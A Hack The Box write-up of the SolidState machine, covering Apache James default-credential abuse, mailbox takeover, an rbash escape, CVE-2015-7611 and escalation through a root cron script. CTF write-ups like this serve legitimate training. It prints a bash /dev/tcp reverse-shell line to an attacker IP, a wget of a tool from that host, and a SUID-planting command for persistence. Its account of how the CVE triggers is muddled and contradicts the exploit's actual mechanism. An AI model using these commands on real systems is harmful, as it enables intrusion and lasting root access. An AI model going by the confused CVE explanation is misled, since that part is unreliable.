# Hack The Box — SolidState

**Platform:** Hack The Box
**Difficulty:** Medium
**OS:** Linux (Debian)
**Target IP:** 10.10.10.51
**Skills:** Apache James Remote Administration default-credential access, mail-based credential harvesting (POP3), restricted shell (`rbash`) escape, Apache James 2.3.2 arbitrary command execution via unsanitized username in its file-based user repository (CVE-2015-7611), world-writable root-owned cron script abuse
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible. Intermediate mail-recovered SSH credentials are also redacted, since they function as reusable secrets the same way flags do.

## Summary
SolidState centers on Apache James, an open-source Java mail server, exposed here in a version with both a trivial default-credential issue and a far more serious authenticated remote-code-execution bug. The admin interface's default credentials are used first simply to reset every mailbox's password and read the mail — which directly hands over SSH credentials for a restricted-shell account. Escaping that restriction is a one-line fix, but the box's actual intended path instead abuses a documented James vulnerability where a maliciously-crafted username gets used unsanitized as a filesystem path, letting an attacker plant and later trigger arbitrary code execution. Root comes from a world-writable script that a root-owned cron job executes on a schedule.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 22 | SSH |
| 25 | SMTP |
| 80 | HTTP (Apache 2.4.25, Debian) |
| 110 | POP3 (JAMES pop3d 2.3.2) |
| 119 | NNTP (JAMES nntpd) |
| 4555 | JAMES Remote Administration Tool 2.3.2 |

### Web enumeration
The site ("Solid State Security") is a simple three-page brochure site with a contact form that only ever POSTs back to the homepage — a dead end. Directory brute-forcing turns up nothing further. The real target is the cluster of **Apache James** mail-server ports (25/110/119/4555) — James being an uncommon enough service on HTB that its presence strongly signals it's the intended attack surface, and its exact version (2.3.2) is disclosed directly by the admin port's banner.

## Initial Access

**Technique 1: Apache James Remote Administration default credentials → mailbox password reset → credential harvesting**

```bash
nc 10.10.10.51 4555
```
Default credentials for James' administration tool, `root:root`, work immediately — a startling but well-documented default that's frequently left unchanged. With admin access, every mailbox's password can simply be reset directly, with no need to crack or guess anything:
```
listusers
setpassword james newpassword123
```
(repeated for each of the five accounts found). With passwords now known for every mailbox, each inbox is checked over POP3:
```bash
telnet 10.10.10.51 110
USER john
PASS newpassword123
RETR 1
```
Reading through each account's mail in turn eventually surfaces a message addressed to `mindy` about a temporary password, and — checking `mindy`'s own inbox next — a follow-up message containing **SSH login credentials** directly in plaintext:
```
creds : mindy : [REDACTED]
```
```bash
ssh mindy@10.10.10.51
```
Logging in confirms `mindy`'s shell is set to `/bin/rbash` (restricted bash) in `/etc/passwd` — a shell that blocks changing directories, using `/` in command paths, and several other common escape vectors.

**Escaping the restricted shell:**
Rather than searching for a complex bypass, the simplest fix is requesting a different shell outright at connection time — since the restriction is enforced by which shell gets launched, not by anything deeper in the SSH session itself:
```bash
ssh mindy@10.10.10.51 -t bash
```
This drops directly into an unrestricted `bash` session instead of the assigned `rbash`.

User flag: `[REDACTED]`

**Technique 2 (intended path): Apache James 2.3.2 arbitrary command execution via unsanitized username (CVE-2015-7611)**

James 2.3.2's **file-based user repository** stores each user's mailbox data using the account's own username as part of the on-disk path, without adequately sanitizing that username first. Because the administration interface (already accessed with the default `root:root` credentials) allows creating new users with arbitrary, attacker-chosen usernames, a username can be crafted that embeds path-traversal sequences and malicious script content, causing James to write that content to a location where it will later be parsed and executed — specifically, into a location in the target user's own shell/session startup path, such that the payload runs **the next time that user authenticates to the mail service** (here, `mindy` logging back in).

The practical effect: triggering this exploit means waiting for (or causing) `mindy` to authenticate against POP3/IMAP again, at which point the previously-planted payload executes under James' own process context. A public exploit script for this exact CVE automates the username-crafting and payload-placement steps; running it against the admin interface, then triggering `mindy`'s login again (re-connecting via SSH, which itself performs a POP3/IMAP-adjacent authentication as part of this mail-server-integrated account setup):
```bash
nc -nlvp <port>
```
```bash
python35513.py <target options>
```
returns a reverse shell running as the James service's own user account — distinct from, and with different privileges than, the `mindy` SSH session obtained via Technique 1, which is why this is documented as the box's actual intended route even though Technique 1 alone is sufficient to read the user flag.

## Privilege Escalation

**Technique: World-writable, root-owned script executed by a scheduled cron job**

Enumerating `/opt` turns up a script that is both **owned by root** and **writable by the current low-privileged user** — an immediate red flag, since any script root executes on a schedule but that a lower-privileged account can modify is a direct privilege-escalation primitive. Confirming it's actually invoked periodically (rather than just sitting unused) is done with **pspy** — a tool that lets an unprivileged user observe process creation system-wide by polling `/proc`, without needing elevated permissions itself:
```bash
wget http://10.10.14.47:8000/pspy64
./pspy64
```
Running it confirms the script executes **every 3 minutes**, consistent with a root crontab entry. The script's own content is a small Python cleanup routine; a reverse-shell payload is appended directly into it:
```python
#!/usr/bin/env python
import os
import sys
try:
    os.system('rm -r /tmp/*')
except:
    sys.exit()
os.system('bash -c "bash -i >& /dev/tcp/10.10.14.47/9001 0>&1"')
```
```bash
nc -nlvp 9001
```
Within the next cron cycle (up to 3 minutes), the script runs as root, reaching the appended line and returning a root shell.

**Alternate method — planting a persistent SUID binary instead of a one-shot shell:**
Rather than (or in addition to) a reverse shell, the same writable-script primitive can instead be used to make a standard system binary permanently privilege-escalating, by having the root-run cron job set the SUID bit on it:
```python
os.system('chmod 4755 /bin/dash')
```
After the next cron cycle, simply running `/bin/dash` directly (with no further exploitation needed) spawns a shell with an **effective UID of root**, since the SUID bit causes it to run with its owner's (root's) privileges regardless of which user invokes it — a more durable foothold than a single reverse-shell callback.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Apache James Remote Administration default credentials | `root:root` was left unchanged on the admin interface, allowing full mailbox control | Change all default credentials immediately after installation; restrict admin interface access to trusted management networks only |
| Plaintext credentials sent over email | SSH login details for `mindy` were sent and stored as plaintext mail content | Never transmit credentials via unencrypted email; use a secure credential-delivery mechanism and require immediate rotation after first use |
| Restricted shell (`rbash`) insufficiently enforced | The restriction could be bypassed simply by requesting a different shell at SSH connection time | Enforce shell restrictions at the account/PAM level (e.g. via `ForceCommand`, chroot jails, or `AllowTcpForwarding no` combined with a properly locked-down restricted environment) rather than relying solely on the shell binary itself |
| Apache James 2.3.2 unsanitized username → arbitrary command execution (CVE-2015-7611) | User-supplied usernames were used directly as filesystem paths in the file-based user repository with no sanitization | Upgrade to James ≥ 2.3.2.1 (or current); validate/sanitize any user-supplied value used to construct a filesystem path |
| World-writable, root-executed cron script | A script invoked periodically by root's crontab had permissions allowing modification by a low-privileged account | Ensure any script executed by a privileged scheduled task is owned by and writable only by root (or another equally trusted account) |

## Tools Used
- Nmap
- Netcat / telnet (James admin and POP3 interaction)
- Searchsploit (CVE-2015-7611 PoC reference)
- SSH
- pspy
- Python
